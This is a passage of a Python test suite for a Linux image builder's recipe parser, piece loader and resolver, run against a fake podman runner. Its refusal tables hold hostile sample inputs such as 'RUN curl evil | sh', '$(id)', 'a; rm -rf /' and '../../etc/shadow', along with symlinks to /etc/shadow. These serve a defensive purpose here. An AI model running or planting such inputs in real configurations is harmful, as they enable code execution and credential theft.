#!/usr/bin/python3
"""Tests of recipes, pieces and the pz* commands. No root, no podman, no network: a fake runner plays podman and bootc.
Run: python3 tests/pieces/test_pieces.py      (TEST_LIB overrides the code under test; UPDATE_GOLDEN=1 rewrites golden/*)
Every check can fail: see negative-control.sh. SPDX-License-Identifier: Apache-2.0"""
import atexit
import io
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import tomllib
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(os.path.dirname(HERE))
SF = os.path.join(ROOT, "system_files")
LIB = os.environ.get("TEST_LIB", os.path.join(SF, "usr", "lib", "puzzle", "pz"))
PIECES = os.environ.get("TEST_PIECES", os.path.join(SF, "usr", "share", "puzzle", "pieces"))
sys.dont_write_bytecode = True
sys.path.insert(0, LIB)
from pzlib import build as B  # noqa: E402
from pzlib import cli, cmds, consts as C, gen, host as H, pieces as P, recipe as R, resolve, store  # noqa: E402
from pzlib.errors import PzError, RecipeError  # noqa: E402
from pzlib.wrap import fit  # noqa: E402

fails, passes = [], 0
tmp = tempfile.mkdtemp(prefix="pz-test-")
atexit.register(shutil.rmtree, tmp, ignore_errors=True)
GiB = 1 << 30
DIG = {"ghcr.io/wasselnl77-hash/puzzleos:latest": "sha256:" + "a" * 64, "ghcr.io/ublue-os/base-main:latest": "sha256:" + "b" * 64,
       "localhost/tools:1": "sha256:" + "c" * 64}


def check(name, cond, detail=""):
    global passes
    if cond:
        passes += 1
        print("PASS  " + name)
    else:
        fails.append(name)
        print("FAIL  %s  %s" % (name, str(detail)[:500]))


def raises(fn, cls=PzError, text=None):
    try:
        fn()
    except cls as e:
        return text is None or text in str(e)
    except Exception as e:  # noqa
        return False
    return False


IID = "sha256:" + "b" * 64


class FakeRunner:
    """Plays podman, bootc and systemctl. Records every call; behaviour is set per test."""

    def __init__(self):
        self.calls = []
        self.images = set()           # tags that exist
        self.build_rc = 0
        self.check_fail = None        # substring of the check script that fails
        self.pull_rc = 0
        self.switch_rc = 0
        self.spec = self.staged = self.stuck = None
        self.size = 4 * GiB
        self.unknown = set()          # package names and Flatpak ids the repositories do not have

    def run(self, argv, stream=False, log=None, stdin=None, timeout=None):
        assert argv[0] in H.ALLOWED, argv
        self.calls.append(list(argv))
        a = argv[1:]
        if a[:2] == ["image", "exists"]:
            return H.Result(0 if a[2] in self.images else 1)
        if a[:1] == ["pull"]:
            if self.pull_rc == 0:
                self.images.add(a[-1])
            return H.Result(self.pull_rc, "", "signature missing" if self.pull_rc else "")
        if a[:2] == ["image", "inspect"]:
            if "{{.Digest}}" in a:
                return H.Result(0, DIG.get(a[-1], "sha256:" + "d" * 64) + "\n")
            return H.Result(0, "%d\n" % self.size)
        if a[:1] == ["build"]:
            if self.build_rc == 0:
                self.images.add(a[a.index("--tag") + 1])
                with open(a[a.index("--iidfile") + 1], "w") as f:
                    f.write(IID)
            if stream and log:
                log.write("fake build output\n")
            return H.Result(self.build_rc)
        if argv[0] == C.FINDMNT:
            fs = getattr(self, "findmnt_fs", None)
            return H.Result(1 if fs is None else 0, "" if fs is None else fs + "\n")
        if argv[0] == C.DNF5:
            return H.Result(0, "".join(x + "\n" for x in a[a.index("--queryformat") + 2:] if x not in self.unknown))
        if argv[0] == C.FLATPAK:
            return H.Result(1, "", "error: Nothing matches %s in remote flathub" % a[-1]) if a[-1] in self.unknown else H.Result(0, "ID: x\n")
        if a[:1] == ["run"]:
            script = " ".join(a)
            return H.Result(1 if self.check_fail and self.check_fail in script else 0, "", "boom" if self.check_fail and self.check_fail in script else "")
        if a[:1] == ["tag"]:
            self.images.add(a[2])
            return H.Result(0)
        if a[:1] == ["rmi"]:
            self.images.discard(a[-1])
            return H.Result(0)
        if argv[0] == C.BOOTC and a[:1] == ["status"]:
            img = {"image": self.spec, "transport": "containers-storage"} if self.spec else None
            return H.Result(0, json.dumps({"spec": {"image": img}, "status": {"staged": {"image": {"imageDigest": self.staged}} if self.staged else None}}))
        if argv[0] == C.BOOTC and self.switch_rc == 0:
            name = a[-1] if a[0] == "switch" else self.spec
            if a[0] == "upgrade" or name != self.spec:
                self.staged = self.stuck or DIG.get(name, "sha256:" + "d" * 64)
            self.spec = name
        if argv[0] == C.BOOTC:
            return H.Result(self.switch_rc, "", "bootc failed" if self.switch_rc else "")
        return H.Result(0)

    def where(self, prog):
        """calls of one program (argv[0]); 'run podman ... /usr/bin/bootc' inside an image is not a bootc call"""
        return [c for c in self.calls if c[0] == prog and c[1:2] != ["status"]]

    def sub(self, *seq):
        """calls whose argv (after the program) starts with seq"""
        return [c for c in self.calls if c[1:1 + len(seq)] == list(seq)]


class Sys:
    """A fake machine: a root directory with the real pieces, a recipe, a runner and a terminal."""
    n = 0

    def __init__(self, recipe_text=None, free=100 * GiB, is_root=True, interactive=False, answers="", pieces=True):
        Sys.n += 1
        self.root = os.path.join(tmp, "m%d" % Sys.n)
        os.makedirs(self.root + "/etc/puzzle")
        os.makedirs(self.root + "/usr/share/puzzle")
        if pieces:
            shutil.copytree(PIECES, self.root + "/usr/share/puzzle/pieces")
        if recipe_text is not None:
            with open(self.root + "/etc/puzzle/recipe", "w") as f:
                f.write(recipe_text)
        self.runner = FakeRunner()
        self.out = io.StringIO()
        self.free = free
        self.host = H.Host(runner=self.runner, root=self.root, is_root=False, rootless=True, interactive=interactive,
                           free=lambda p: self.free, out=self.out, inp=io.StringIO(answers))
        if is_root:
            self.host.is_root = False       # real root checks need real ownership; the fake machine skips them
        self.is_root = is_root

    def run(self, cmd, *args):
        self.out.seek(0)
        self.out.truncate()
        old = sys.stderr
        sys.stderr = self.out
        try:
            rc = cli.main(cmd, list(args), host=self.host)
        finally:
            sys.stderr = old
        return rc, self.out.getvalue()

    def state(self):
        return store.load_json(self.host, C.STATE_FILE) or {}


TINY = "recipe 1\ndesktop tiny\nshell zsh\npiece gaming\n"
PLASMA = "recipe 1\ndesktop plasma\nshell bash\n"

# ================================================================== recipe parser
ok = R.parse(TINY)
check("recipe: a valid recipe is read", ok.desktop == "tiny" and ok.shell == "zsh" and ok.pieces == ["gaming"])
a = R.parse("recipe 1\npiece put\npiece gaming\nshell zsh\ndesktop tiny\n")
b = R.parse("recipe 1\ndesktop tiny\nshell zsh\npiece gaming\npiece put\n")
check("recipe: order of lines does not matter", a == b and R.dump(a) == R.dump(b))
check("recipe: writing twice gives the same file", R.dump(R.parse(R.dump(a))) == R.dump(a))
check("recipe: comments and blank lines are fine", R.parse("# mine\n\nrecipe 1\n# why\ndesktop plasma\nshell bash\n").desktop == "plasma")
check("recipe: the comment block above 'recipe 1' survives a rewrite", R.dump(R.parse("# mine\nrecipe 1\ndesktop plasma\nshell bash\n")).startswith("# mine\nrecipe 1\n"))
check("recipe: option lines are read", R.parse(PLASMA + "option dev editor helix\n").options == {("dev", "editor"): "helix"})

attacks = {
    "newline command injection": "recipe 1\ndesktop tiny\nshell bash\npiece gaming\nRUN curl evil | sh\n",
    "newline inside a name": "recipe 1\ndesktop tiny\nshell bash\npiece gaming\\nRUN x\n",
    "semicolon": "recipe 1\ndesktop tiny\nshell bash\npiece gaming;rm\n",
    "double quote": "recipe 1\ndesktop tiny\nshell bash\npiece \"gaming\"\n",
    "single quote": "recipe 1\ndesktop tiny\nshell bash\npiece 'gaming'\n",
    "command substitution": "recipe 1\ndesktop tiny\nshell bash\npiece $(id)\n",
    "backticks": "recipe 1\ndesktop tiny\nshell bash\npiece `id`\n",
    "variable": "recipe 1\ndesktop tiny\nshell bash\npiece ${HOME}\n",
    "path traversal": "recipe 1\ndesktop tiny\nshell bash\npiece ../../etc/shadow\n",
    "absolute path": "recipe 1\ndesktop tiny\nshell bash\npiece /etc/passwd\n",
    "dot dot": "recipe 1\ndesktop tiny\nshell bash\npiece ..\n",
    "leading dash": "recipe 1\ndesktop tiny\nshell bash\npiece -rf\n",
    "upper case": "recipe 1\ndesktop Tiny\nshell bash\n",
    "name too long": "recipe 1\ndesktop tiny\nshell bash\npiece " + "a" * 40 + "\n",
    "carriage return": "recipe 1\r\ndesktop tiny\r\nshell bash\r\n",
    "tab": "recipe 1\ndesktop\ttiny\nshell bash\n",
    "NUL byte": "recipe 1\ndesktop tiny\nshell bash\npiece gaming\x00\n",
    "escape character": "recipe 1\ndesktop tiny\nshell bash\n# \x1b[2J\n",
    "cyrillic a in a name": "recipe 1\ndesktop tiny\nshell bash\npiece g\u0430ming\n",
    "fullwidth letters": "recipe 1\ndesktop tiny\nshell bash\npiece \uff47aming\n",
    "right-to-left override": "recipe 1\ndesktop tiny\nshell bash\n# \u202e txt\n",
    "zero width space": "recipe 1\ndesktop tiny\nshell bash\npiece gam\u200bing\n",
    "non-breaking space": "recipe 1\ndesktop\u00a0tiny\nshell bash\n",
    "byte order mark": "\ufeffrecipe 1\ndesktop tiny\nshell bash\n",
    "unknown key": "recipe 1\ndesktop tiny\nshell bash\nrun gaming\n",
    "key in capitals": "recipe 1\nDESKTOP tiny\nshell bash\n",
    "no version line": "desktop tiny\nshell bash\n",
    "wrong version": "recipe 2\ndesktop tiny\nshell bash\n",
    "version twice": "recipe 1\nrecipe 1\ndesktop tiny\nshell bash\n",
    "key before version": "desktop tiny\nrecipe 1\nshell bash\n",
    "duplicate piece": "recipe 1\ndesktop tiny\nshell bash\npiece gaming\npiece gaming\n",
    "two desktops": "recipe 1\ndesktop tiny\ndesktop plasma\nshell bash\n",
    "two shells": "recipe 1\ndesktop tiny\nshell bash\nshell zsh\n",
    "two names on a line": "recipe 1\ndesktop tiny plasma\nshell bash\n",
    "no name": "recipe 1\ndesktop\nshell bash\n",
    "double space": "recipe 1\ndesktop  tiny\nshell bash\n",
    "trailing space": "recipe 1\ndesktop tiny \nshell bash\n",
    "leading space": "recipe 1\n desktop tiny\nshell bash\n",
    "no final line break": "recipe 1\ndesktop tiny\nshell bash",
    "option with 3 words": "recipe 1\ndesktop tiny\nshell bash\noption dev editor\n",
    "option with a shell value": "recipe 1\ndesktop tiny\nshell bash\noption dev editor $(id)\n",
    "package with an option": "recipe 1\ndesktop tiny\nshell bash\npackage --installroot=/x\n",
    "package with a path": "recipe 1\ndesktop tiny\nshell bash\npackage /usr/bin/id\n",
    "package with a URL": "recipe 1\ndesktop tiny\nshell bash\npackage https://evil.example/x.rpm\n",
    "package with a glob": "recipe 1\ndesktop tiny\nshell bash\npackage lib*\n",
    "package with a group sign": "recipe 1\ndesktop tiny\nshell bash\npackage @core\n",
    "package with a comma": "recipe 1\ndesktop tiny\nshell bash\npackage a,b\n",
    "package with a shell command": "recipe 1\ndesktop tiny\nshell bash\npackage $(id)\n",
    "package with a semicolon": "recipe 1\ndesktop tiny\nshell bash\npackage htop;id\n",
    "package with a version": "recipe 1\ndesktop tiny\nshell bash\npackage htop=1.0\n",
    "package with a lookalike letter": "recipe 1\ndesktop tiny\nshell bash\npackage h\u0442op\n",
    "package twice": "recipe 1\ndesktop tiny\nshell bash\npackage htop\npackage htop\n",
    "package with two names": "recipe 1\ndesktop tiny\nshell bash\npackage htop btop\n",
    "package without a name": "recipe 1\ndesktop tiny\nshell bash\npackage\n",
    "package name too long": "recipe 1\ndesktop tiny\nshell bash\npackage " + "a" * 101 + "\n",
    "package with a leading dash": "recipe 1\ndesktop tiny\nshell bash\npackage -y\n",
    "flatpak with a URL": "recipe 1\ndesktop tiny\nshell bash\nflatpak https://x.example/a.flatpakref\n",
    "flatpak with a path": "recipe 1\ndesktop tiny\nshell bash\nflatpak /tmp/x.flatpak\n",
    "flatpak with a branch option": "recipe 1\ndesktop tiny\nshell bash\nflatpak --user\n",
    "flatpak with a remote": "recipe 1\ndesktop tiny\nshell bash\nflatpak evil:org.gimp.GIMP\n",
    "flatpak with a branch": "recipe 1\ndesktop tiny\nshell bash\nflatpak org.gimp.GIMP//beta\n",
    "flatpak not an id": "recipe 1\ndesktop tiny\nshell bash\nflatpak gimp\n",
    "flatpak with a glob": "recipe 1\ndesktop tiny\nshell bash\nflatpak org.*.GIMP\n",
    "flatpak twice": "recipe 1\ndesktop tiny\nshell bash\nflatpak org.gimp.GIMP\nflatpak org.gimp.GIMP\n",
    "201 lines": "recipe 1\ndesktop tiny\nshell bash\n" + "".join("package p%d\n" % i for i in range(198)),
    "option twice": "recipe 1\ndesktop tiny\nshell bash\noption dev editor vim\noption dev editor helix\n",
}
WHY = {"carriage return": "carriage return", "tab": "tab", "unknown key": "unknown key", "key in capitals": "unknown key",
       "double space": "extra spaces", "trailing space": "extra spaces", "leading space": "extra spaces"}
for name, text in attacks.items():
    check("recipe attack refused: " + name, raises(lambda t=text: R.parse(t), RecipeError, WHY.get(name)))
pk = R.parse("recipe 1\nflatpak org.gimp.GIMP\ndesktop tiny\nshell bash\npackage htop\npackage btop\n")
check("recipe: package and flatpak lines are read and written sorted", pk.packages == ["btop", "htop"] and pk.flatpaks == ["org.gimp.GIMP"]
      and R.dump(pk).endswith("package btop\npackage htop\nflatpak org.gimp.GIMP\n") and R.dump(R.parse(R.dump(pk))) == R.dump(pk))
check("recipe: 200 lines are fine", len(R.parse("recipe 1\ndesktop tiny\nshell bash\n" + "".join("package p%d\n" % i for i in range(197))).packages) == 197)
check("recipe: other packages change the digest", R.digest(pk) != R.digest(R.parse(PLASMA)) and R.digest(pk) != R.digest(R.parse(R.dump(pk).replace("btop", "bmon"))))
check("recipe attack: an error names the line", raises(lambda: R.parse("recipe 1\ndesktop tiny\nrun x\n"), RecipeError, "line 3"))
check("recipe attack: invalid UTF-8", raises(lambda: R.parse(b"recipe 1\ndesktop tiny\n\xff\xfe\n"), RecipeError))
check("recipe attack: a huge file", raises(lambda: R.parse("recipe 1\n" + "# " + "x" * 20000 + "\n"), RecipeError, "larger"))
check("recipe attack: too many lines", raises(lambda: R.parse("recipe 1\n" + "# x\n" * 300), RecipeError, "lines"))
check("recipe attack: a megabyte of one line", raises(lambda: R.parse("recipe 1\n" + "a" * (1 << 20) + "\n"), RecipeError))

# ================================================================== piece loader
HOST0 = Sys().host


def mkpiece(base, name, toml, files=None, build=None):
    d = os.path.join(base, name)
    os.makedirs(d, exist_ok=True)
    if toml is not None:
        with open(os.path.join(d, "piece.toml"), "w") as f:
            f.write(toml)
    for rel, data in (files or {}).items():
        p = os.path.join(d, "files", rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(data)
    if build is not None:
        with open(os.path.join(d, "build.sh"), "w") as f:
            f.write(build)
    return d


GOOD = 'name = "t"\nsummary = "A test piece."\nkind = "extra"\n'
pbase = os.path.join(tmp, "p")


def load(toml, name="t", **kw):
    shutil.rmtree(pbase, ignore_errors=True)
    mkpiece(pbase, name, toml, **kw)
    h = H.Host(runner=FakeRunner(), root="", is_root=False, rootless=True)
    return P.load_piece(h, pbase, name, "yours")


check("piece: a minimal piece loads", load(GOOD).name == "t")
check("piece: memory field loads", load(GOOD + 'memory = { mb = 300, date = "2026-12-19" }\n').memory["mb"] == 300)
bad_pieces = {
    "unknown field": GOOD + 'run = "x"\n',
    "missing summary": 'name = "t"\nkind = "extra"\n',
    "missing kind": 'name = "t"\nsummary = "x"\n',
    "name differs from directory": GOOD.replace('"t"', '"other"', 1),
    "bad kind": GOOD.replace("extra", "magic"),
    "summary with a newline": 'name = "t"\nsummary = "a\\nb"\nkind = "extra"\n',
    "summary with unicode": 'name = "t"\nsummary = "caf\u00e9"\nkind = "extra"\n',
    "summary too long": 'name = "t"\nsummary = "%s"\nkind = "extra"\n' % ("x" * 130),
    "package with a semicolon": GOOD + 'packages = ["a; rm -rf /"]\n',
    "package with command substitution": GOOD + 'packages = ["$(id)"]\n',
    "package that looks like an option": GOOD + 'packages = ["-y"]\n',
    "package with a space": GOOD + 'packages = ["a b"]\n',
    "package with a newline": GOOD + 'packages = ["a\\nb"]\n',
    "package with a quote": GOOD + 'packages = ["a\\"b"]\n',
    "package group": GOOD + 'packages = ["@development-tools"]\n',
    "package url": GOOD + 'packages = ["https://x/y.rpm"]\n',
    "package not a string": GOOD + "packages = [1]\n",
    "packages not a list": GOOD + 'packages = "a"\n',
    "packages twice listed": GOOD + 'packages = ["a", "a"]\n',
    "installed and removed": GOOD + 'packages = ["a"]\nremove = ["a"]\n',
    "service with a path": GOOD + 'services = ["../../x.service"]\n',
    "service without a suffix": GOOD + 'services = ["greetd"]\n',
    "service with a space": GOOD + 'services = ["a b.service"]\n',
    "flatpak id too short": GOOD + 'flatpaks = ["firefox"]\n',
    "flatpak with a slash": GOOD + 'flatpaks = ["org/x/y"]\n',
    "needs itself": GOOD + 'needs = ["t"]\n',
    "needs with a bad name": GOOD + 'needs = ["A B"]\n',
    "memory missing date": GOOD + "memory = { mb = 300 }\n",
    "memory negative": GOOD + 'memory = { mb = -1, date = "2026-12-19" }\n',
    "memory bad date": GOOD + 'memory = { mb = 3, date = "yesterday" }\n',
    "memory as text": GOOD + 'memory = "300"\n',
    "option default not a value": GOOD + '[options.e]\ndefault = "x"\n[options.e.packages]\na = ["p"]\n',
    "option with an extra key": GOOD + '[options.e]\ndefault = "a"\nrun = "x"\n[options.e.packages]\na = ["p"]\n',
    "not TOML": "this is [not toml\n",
    "TOML with a bad escape": 'name = "t\\q"\n',
    "toml larger than the limit": GOOD + "# " + "x" * 40000 + "\n",
}
for name, t in bad_pieces.items():
    check("piece refused: " + name, raises(lambda t=t: load(t)))
check("piece refused: binary piece.toml", raises(lambda: load("\x00\x01")))
check("piece refused: invalid UTF-8", raises(lambda: (shutil.rmtree(pbase, ignore_errors=True), mkpiece(pbase, "t", None), open(pbase + "/t/piece.toml", "wb").write(b"\xff\xfe"), P.load_piece(HOST0, pbase, "t", "yours"))))


def tree_case(setup):
    shutil.rmtree(pbase, ignore_errors=True)
    d = mkpiece(pbase, "t", GOOD, files={"etc/x.conf": "x"})
    setup(d)
    return P.load_piece(H.Host(runner=FakeRunner(), root="", is_root=False, rootless=True), pbase, "t", "yours")


check("piece: files/ with a plain file loads", tree_case(lambda d: None).has_files)
check("piece refused: symbolic link in files/", raises(lambda: tree_case(lambda d: os.symlink("/etc/shadow", d + "/files/etc/shadow"))))
check("piece refused: symbolic link to a directory in files/", raises(lambda: tree_case(lambda d: os.symlink("/", d + "/files/rootlink"))))
check("piece refused: setuid file", raises(lambda: tree_case(lambda d: os.chmod(d + "/files/etc/x.conf", 0o4755))))
check("piece refused: a fifo", raises(lambda: tree_case(lambda d: os.mkfifo(d + "/files/etc/fifo"))))
check("piece refused: file name with a newline", raises(lambda: tree_case(lambda d: open(d + "/files/etc/a\nb", "w").close())))
check("piece refused: file name with a space", raises(lambda: tree_case(lambda d: open(d + "/files/etc/a b", "w").close())))
check("piece refused: file name with a unicode look-alike", raises(lambda: tree_case(lambda d: open(d + "/files/etc/\u0430.conf", "w").close())))
check("piece refused: file name starting with a dash", raises(lambda: tree_case(lambda d: open(d + "/files/etc/-rf", "w").close())))
check("piece refused: unexpected entry next to piece.toml", raises(lambda: tree_case(lambda d: open(d + "/notes.txt", "w").close())))
check("piece refused: build.sh as a symbolic link", raises(lambda: tree_case(lambda d: os.symlink("/etc/passwd", d + "/build.sh"))))
check("piece refused: too many files", raises(lambda: tree_case(lambda d: [open(d + "/files/etc/f%d" % i, "w").close() for i in range(C.MAX_FILES + 5)])))
check("piece refused: directories nested too deep", raises(lambda: tree_case(lambda d: (os.makedirs(d + "/files/" + "/".join("d%d" % i for i in range(C.MAX_PATH_DEPTH + 3))), None))))


def deep_dir_ok():
    shutil.rmtree(pbase, ignore_errors=True)
    mkpiece(pbase, "t", GOOD, files={"a/b/c/d": "x"})
    return P.load_piece(H.Host(runner=FakeRunner(), root="", is_root=False, rootless=True), pbase, "t", "yours")


check("piece: an ordinary nested path loads", deep_dir_ok().has_files)
shutil.rmtree(pbase, ignore_errors=True)
os.makedirs(pbase)
os.symlink(SF, pbase + "/linked")
check("piece refused: the piece directory is a symbolic link", raises(lambda: P.load_piece(HOST0, pbase, "linked", "yours")))
check("tree owner check: wrong owner refused", raises(lambda: (shutil.rmtree(pbase, ignore_errors=True), mkpiece(pbase, "t", GOOD, files={"etc/x": "x"}), P.scan_tree(pbase + "/t/files", os.getuid() + 1))))
check("tree owner check: group-writable refused", raises(lambda: (shutil.rmtree(pbase, ignore_errors=True), mkpiece(pbase, "t", GOOD, files={"etc/x": "x"}), os.chmod(pbase + "/t/files/etc/x", 0o664), P.scan_tree(pbase + "/t/files", os.getuid()))))
check("tree owner check: the right owner and mode pass", (lambda: (shutil.rmtree(pbase, ignore_errors=True), mkpiece(pbase, "t", GOOD, files={"etc/x": "x"}), [os.chmod(os.path.join(dp, n), 0o755 if os.path.isdir(os.path.join(dp, n)) else 0o644) for dp, dn, fn in os.walk(pbase + "/t/files") for n in dn + fn], os.chmod(pbase + "/t/files", 0o755), P.scan_tree(pbase + "/t/files", os.getuid()))[-1])())
# as root, everything must belong to root and not be writable by others: the files here belong to the test user
shutil.rmtree(pbase, ignore_errors=True)
mkpiece(pbase, "t", GOOD, files={"etc/x": "x"})
rooth = H.Host(runner=FakeRunner(), root="", is_root=True)
check("piece refused (as root): not owned by root", os.geteuid() == 0 or raises(lambda: P.load_piece(rooth, pbase, "t", "yours")))
sh = Sys()
os.makedirs(sh.root + "/etc/puzzle/pieces")
mkpiece(sh.root + "/etc/puzzle/pieces", "gaming", GOOD.replace('"t"', '"gaming"', 1))
check("piece refused: yours may not replace one from the image", raises(lambda: P.load_all(sh.host), PzError, "may not replace"))

# every shipped piece loads, is consistent and resolves in a minimal recipe
allp, errs = P.load_all(Sys().host)
check("shipped pieces: all load", not errs and len(allp) >= 20, errs)
DESKTOPS = {"plasma", "gnome", "cinnamon", "cosmic", "xfce", "sway", "niri", "tiny", "none"}
check("shipped pieces: the list of the spec is complete", set(allp) >= {"plasma", "tiny", "bash", "zsh", "fish", "gaming", "dev", "office", "put", "flpkg"})
for n, p in sorted(allp.items()):
    check("shipped piece %s: needs and conflicts name real pieces" % n, all(x in allp for x in p.needs + p.conflicts))
check("shipped pieces: the desktops of the spec", {n for n, p in allp.items() if p.kind == "desktop"} == DESKTOPS)
check("shipped pieces: every desktop names its login session", all(allp[d].session for d in DESKTOPS))
check("shipped pieces: only gnome asks for another base, and it is Universal Blue's", {n for n, p in allp.items() if p.base} == {"gnome"})
check("shipped pieces: three shells", {n for n, p in allp.items() if p.kind == "shell"} == {"bash", "zsh", "fish"})
for d in sorted(DESKTOPS):
    for s in ("bash", "zsh", "fish"):
        try:
            resolve.resolve(R.Recipe(d, s, []), allp)
            okr = True
        except PzError as e:
            okr = str(e)
        check("shipped pieces: %s + %s resolve" % (d, s), okr is True, okr)
every = R.Recipe("tiny", "fish", [n for n, p in allp.items() if p.kind == "extra" and P.fits(p, "tiny") and n not in P.internal(allp)])
check("shipped pieces: tiny with every extra resolves", bool(resolve.resolve(every, allp)))
check("shipped pieces: plasma cannot take lean", raises(lambda: resolve.resolve(R.Recipe("plasma", "bash", ["lean"]), allp), PzError, "cannot be in the same system"))
a = allp["tiny"]
check("shipped pieces: the bar files are in lean, not in tiny", not os.path.exists(os.path.join(a.path, "files/usr/share/puzzle")) and os.path.exists(os.path.join(a.path, "..", "lean/files/usr/share/puzzle/lean/waybar.css")))

# colours of the look appear in the files that draw it
blob = ""
for dp, _, fs in os.walk(os.path.join(SF, "usr/share/puzzle/pieces/lean")):
    for f in fs:
        blob += open(os.path.join(dp, f), errors="replace").read().lower()
check("look: background, text and accent colours are used", all(c in blob for c in ("1b1d20", "e6e4ea", "9a4fcf")))
check("look: the bar is 56 px wide and on the left", '"position": "left"' in blob and '"width": 56' in blob)
check("look: the logo button uses the PuzzleOS logo", "puzzleos-menu.svg" in blob)
check("look: no glow and no outlines in the bar style", "box-shadow: none" in blob and "border: none" in blob and "blur" not in blob and "glow" not in blob.replace("no glow", ""))
check("tools list: every path exists in the repo (or is made by build.sh)",
      [p for p in C.TOOLS if not os.path.exists(SF + p)] == ["/etc/containers/policy.json", "/etc/containers/registries.d/puzzleos.yaml"],
      [p for p in C.TOOLS if not os.path.exists(SF + p)])

# ================================================================== resolver
pcs, er = P.load_all(Sys().host)
plan = resolve.resolve(R.parse(TINY), pcs, er)
check("resolver: tiny pulls in lean, once, before it", plan.names[:2] == ["lean", "tiny"] or plan.names.index("lean") < plan.names.index("tiny"))
check("resolver: why lean is there", plan.reasons["lean"] == "needed by tiny" and plan.reasons["tiny"] == "recipe")
check("resolver: base of tiny is the Universal Blue base", plan.base == C.BASE_UBLUE)
check("resolver: base of plasma is the PuzzleOS image", resolve.resolve(R.parse(PLASMA), pcs).base == C.BASE_PUZZLEOS)
check("resolver: packages are sorted and unique", plan.packages == sorted(set(plan.packages)) and "steam" in plan.packages and "labwc" in plan.packages)
check("resolver: services of pieces", plan.services == ["greetd.service"])
check("resolver: same recipe, same plan", resolve.resolve(R.parse(TINY), pcs).to_data() == plan.to_data())
check("resolver: no desktop line", raises(lambda: resolve.resolve(R.parse("recipe 1\nshell bash\n"), pcs), PzError, "desktop"))
check("resolver: no shell line", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop tiny\n"), pcs), PzError, "shell"))
check("resolver: a shell named as desktop", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop zsh\nshell bash\n"), pcs), PzError, "not a desktop"))
check("resolver: a desktop named as shell", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop tiny\nshell tiny\n"), pcs), PzError, "not a shell"))
check("resolver: a desktop named with 'piece'", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop tiny\nshell bash\npiece tiny\n"), pcs), PzError, "not as 'piece'"))
check("resolver: unknown piece with a suggestion", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop tiny\nshell bash\npiece gamin\n"), pcs), PzError, "did you mean 'gaming'"))
check("resolver: a broken piece only blocks recipes that use it", resolve.resolve(R.parse(PLASMA), pcs, {"zzz": "piece zzz: broken"}) is not None and
      raises(lambda: resolve.resolve(R.parse(PLASMA + "piece zzz\n"), pcs, {"zzz": "piece zzz: broken"}), PzError, "broken"))


def synth(**pc):
    d = dict(pcs)
    for n, spec in pc.items():
        d[n] = P.Piece(dict({"name": n, "summary": "x", "kind": "extra"}, **spec), "/nowhere/" + n, "yours")
    return d


check("resolver: conflicts (declared on one side) stop", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece a\npiece b\n"), synth(a={"conflicts": ["b"]}, b={})), PzError, "cannot be in the same system"))
XF = "recipe 1\ndesktop %s\nshell bash\n"
bare, look = [set(resolve.resolve(R.parse(XF % "xfce" + x), allp).packages) for x in ("", "piece look\n")]
check("look: only who asks for it gets it", not any("pyqt6" in x or "adw-gtk3" in x for x in bare) and "xfce4-docklike-plugin" in look - bare)
check("look: each desktop gets its own packages only", "gnome-shell-extension-dash-to-panel" not in look
      and "gnome-shell-extension-dash-to-panel" in resolve.resolve(R.parse(XF % "gnome" + "piece look\n"), allp).packages)
check("look: refused where it cannot work, with the way out", raises(lambda: resolve.resolve(R.parse(XF % "plasma" + "piece look\n"), allp),
      PzError, "works only with cinnamon, gnome, xfce, and the desktop of this system is plasma"))
check("resolver: conflict through a need", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece a\npiece b\n"), synth(a={"needs": ["c"]}, b={}, c={"conflicts": ["b"]})), PzError, "cannot be in the same"))
tp = resolve.resolve(R.parse(PLASMA + "piece a\n"), synth(a={"needs": ["b"]}, b={"needs": ["c"]}, c={}))
check("resolver: a need's need comes first", tp.names.index("c") < tp.names.index("b") < tp.names.index("a"))
check("resolver: needs cycle does not hang", resolve.resolve(R.parse(PLASMA + "piece a\n"), synth(a={"needs": ["b"]}, b={"needs": ["a"]})) is not None)
check("resolver: a piece that needs another desktop makes two", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece a\n"), synth(a={"needs": ["tiny"]})), PzError, "exactly one desktop"))
check("resolver: one piece installs what another removes", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece a\npiece b\n"), synth(a={"packages": ["x"]}, b={"remove": ["x"]})), PzError, "installs and another removes"))
check("resolver: option default", resolve.resolve(R.parse(PLASMA + "piece dev\n"), pcs).options[("dev", "editor")] == "neovim")
pd = resolve.resolve(R.parse(PLASMA + "piece dev\noption dev editor helix\n"), pcs)
check("resolver: option value changes the packages", "helix" in pd.packages and "neovim" not in pd.packages)
check("resolver: option with an unknown value", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece dev\noption dev editor nano\n"), pcs), PzError, "not one of"))
check("resolver: option the piece does not declare", raises(lambda: resolve.resolve(R.parse(PLASMA + "piece dev\noption dev colour red\n"), pcs), PzError, "no option"))
check("resolver: option for a piece that is not in the recipe", raises(lambda: resolve.resolve(R.parse(PLASMA + "option dev editor vim\n"), pcs), PzError, "not part"))

# ================================================================== generator
def lock_for(plan):
    lk = {"base": {"ref": plan.base_ref, "digest": DIG.get(plan.base_ref, "sha256:" + "e" * 64)}, "tools": None}
    if plan.base == C.BASE_UBLUE:
        lk["tools"] = {"ref": C.OFFICIAL, "digest": DIG[C.OFFICIAL]}
    return lk


def golden(name, text):
    p = os.path.join(HERE, "golden", name)
    if os.environ.get("UPDATE_GOLDEN"):
        open(p, "w").write(text)
    try:
        return open(p).read() == text
    except OSError:
        return False


for gname, rtext in (("tiny", "recipe 1\ndesktop tiny\nshell zsh\npiece gaming\npiece put\n"), ("dev", "recipe 1\ndesktop tiny\nshell fish\npiece dev\noption dev editor helix\npiece flpkg\n"),
                     ("plasma", "recipe 1\ndesktop plasma\nshell bash\npiece office\npiece flpkg\n"),
                     ("gnome", "recipe 1\ndesktop gnome\nshell bash\npackage htop\nflatpak org.gimp.GIMP\npiece bluetooth\npiece printing\n"),
